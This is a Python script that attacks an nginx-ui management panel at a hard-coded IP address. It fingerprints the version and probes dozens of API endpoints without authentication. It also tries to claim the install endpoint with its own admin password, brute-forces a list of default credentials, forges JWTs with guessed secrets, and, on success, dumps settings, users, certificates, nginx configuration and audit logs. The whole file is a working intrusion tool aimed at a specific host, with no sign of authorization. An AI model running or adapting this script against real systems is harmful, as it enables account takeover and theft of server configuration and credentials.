import json, re, ssl, time, urllib.request, urllib.error, base64

ctx = ssl.create_default_context()
ctx.check_hostname = False
ctx.verify_mode = ssl.CERT_NONE
UA = {"User-Agent": "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 Chrome/126 Safari/537.36"}
BASE = "http://38.145.218.130:9000"
S = urllib.request.build_opener(urllib.request.HTTPSHandler(context=ctx))

def req(url, method="GET", headers=None, body=None, timeout=15):
    h = dict(UA)
    if headers: h.update(headers)
    data = None
    if body is not None:
        if isinstance(body, (dict, list)):
            body = json.dumps(body); h.setdefault("Content-Type", "application/json")
        data = body.encode()
    r = urllib.request.Request(url, data=data, method=method, headers=h)
    t = time.time()
    try:
        resp = S.open(r, timeout=timeout)
        st = resp.status; hd = dict(resp.headers); b = resp.read()
    except urllib.error.HTTPError as e:
        st = e.code; hd = dict(e.headers); b = e.read()
    except Exception as e:
        return 0, {}, (("ERR:" + repr(e)).encode()), time.time() - t
    return st, hd, b, time.time() - t

def txt(b): return b.decode("utf-8", "replace")

def show(tag, st, hd, b, n=400):
    keep = {k: v for k, v in hd.items() if k.lower() in ("server","content-type","location","set-cookie","x-powered-by","www-authenticate")}
    print(f"--- {tag} -> {st} len={len(b)} {keep}")
    print(txt(b)[:n].replace("\n", " "))
    print(flush=True)

print("=== A. fingerprint ===")
st, hd, b, dt = req(BASE + "/")
show("GET /", st, hd, b, 600)
html = txt(b)
assets = sorted(set(re.findall(r'(?:src|href)=["\']([^"\']+)["\']', html)))
print("assets:", assets[:40])
js_all = ""
for a in assets:
    if a.endswith(".js") or ".js?" in a:
        u = a if a.startswith("http") else BASE + (a if a.startswith("/") else "/" + a)
        st2, hd2, b2, _ = req(u)
        print("js", u, st2, len(b2))
        js_all += txt(b2)[:400000]
        time.sleep(0.3)
for pat in [r'version["\']?\s*[:=]\s*["\']([0-9]+\.[0-9]+\.[0-9]+[^"\']*)', r'nginx-ui[/ @]*v?([0-9]+\.[0-9]+\.[0-9]+)', r'v([0-9]+\.[0-9]+\.[0-9]+)']:
    m = re.findall(pat, js_all, re.I)
    print("ver-pat", pat[:30], m[:10])
# api routes mentioned in JS
apis = sorted(set(re.findall(r'/api/[a-zA-Z0-9_\-/{}.]+', js_all)))
print("api strings in JS:", len(apis), apis[:200])

print("=== B. endpoint matrix (anon GET) ===")
paths = ["/api/install","/api/settings","/api/overview","/api/nginx/status","/api/nginx/configuration",
 "/api/nginx/configuration/history","/api/nginx/upstreams","/api/nginx/resolves","/api/nginx/init",
 "/api/nginx","/api/sites","/api/sites/enable","/api/streams","/api/certs","/api/users",
 "/api/audit-logs","/api/audit","/api/analytic","/api/analytic/nodes","/api/debug","/api/debug/requests",
 "/api/debug/request-trace","/api/debug/trace","/api/debug/requests/trace","/api/node","/api/nodes",
 "/api/api-tokens","/api/tokens","/api/auth","/api/health","/api/status","/api/version","/api/current",
 "/api/upstreams","/api/login","/api/user","/api/user/info","/api/ping","/api/info","/api/system",
 "/api/stat","/api/stats","/api/settings/server","/api/version/check","/api/sites/status","/api/nginx/test"]
for p in paths:
    st, hd, b, dt = req(BASE + p)
    print(f"{p} -> {st} len={len(b)} :: {txt(b)[:180].replace(chr(10),' ')}", flush=True)
    time.sleep(0.25)

print("=== C. POST probes (no-auth) ===")
for p, payload in [("/api/install", {"name":"admin","password":"NgxUiProbe9x!2"}), ("/api/nginx/test", {}), ("/api/nginx/reload", {}), ("/api/login", {"name":"admin","password":"admin"})]:
    st, hd, b, dt = req(BASE + p, "POST", body=payload)
    print(f"POST {p} -> {st} len={len(b)} :: {txt(b)[:250].replace(chr(10),' ')}", flush=True)
    time.sleep(0.4)

print("=== D. default-cred logins ===")
creds = [("admin","admin"),("admin","admin123"),("admin","123456"),("admin","nginx-ui"),("admin","nginxui"),
 ("admin","password"),("admin","admin888"),("admin","Admin@123"),("admin","changeme"),("admin","nginx"),
 ("nginx-ui","nginx-ui"),("nginxui","nginxui"),("root","root"),("root","toor"),("admin","12345678"),
 ("admin","admin@123"),("admin","admin123456"),("administrator","admin"),("admin","NginxUI@123")]
tok = None
for name, pw in creds:
    st, hd, b, dt = req(BASE + "/api/login", "POST", body={"name": name, "password": pw})
    body = txt(b)[:200].replace("\n", " ")
    print(f"login {name}/{pw} -> {st} :: {body}", flush=True)
    if st == 200 and ('"token"' in txt(b) or '"token":' in txt(b)):
        try:
            j = json.loads(b)
            tok = j.get("token") or (j.get("data") or {}).get("token")
        except Exception:
            tok = None
        if tok:
            print("TOKEN FOUND for", name, pw)
            open("/tmp/ngx_tok.txt", "w").write(tok)
            break
    time.sleep(0.45)

print("=== E. JWT forge attempts ===")
jwt_try = []
claims_candidates = [
  {"id": 1, "name": "admin", "exp": 2000000000},
  {"id": 1, "name": "admin", "role": "admin", "exp": 2000000000},
  {"uid": 1, "name": "admin", "exp": 2000000000},
  {"id": 1, "name": "admin", "exp": 2000000000, "iat": 1700000000},
]
secrets = ["nginx-ui", "nginxui", "secret", "123456", "admin", "jwt_secret", "nginx_ui", ""]
def b64u(x): return base64.urlsafe_b64encode(x).rstrip(b"=")
import hmac, hashlib
def make_jwt(claims, sec):
    h = b64u(json.dumps({"alg":"HS256","typ":"JWT"}).encode())
    p = b64u(json.dumps(claims).encode())
    sig = hmac.new(sec.encode(), h + b"." + p, hashlib.sha256).digest()
    return (h + b"." + p + b"." + b64u(sig)).decode()
for claims in claims_candidates:
    for sec in secrets:
        t = make_jwt(claims, sec)
        st, hd, b, dt = req(BASE + "/api/settings", headers={"Authorization": "Bearer " + t})
        if st != 403:
            print("JWT forge hit", claims, repr(sec), st, txt(b)[:200])
            jwt_try.append((claims, sec, st, txt(b)[:300]))
        time.sleep(0.12)
print("jwt_try:", jwt_try[:10])

if tok:
    print("=== F. authenticated dump ===")
    H = {"Authorization": "Bearer " + tok}
    for p in ["/api/settings", "/api/overview", "/api/nginx/status", "/api/nginx/configuration",
              "/api/nginx/configuration?path=/etc/nginx/nginx.conf", "/api/nginx/upstreams",
              "/api/sites", "/api/streams", "/api/users", "/api/certs", "/api/audit-logs",
              "/api/debug/requests", "/api/debug/request-trace"]:
        st, hd, b, dt = req(BASE + p, headers=H)
        print(f"AUTH GET {p} -> {st} len={len(b)}")
        print(txt(b)[:1500].replace("\n", " "), flush=True)
        time.sleep(0.3)
else:
    print("no token; skip auth dump")
print("DONE", time.time())
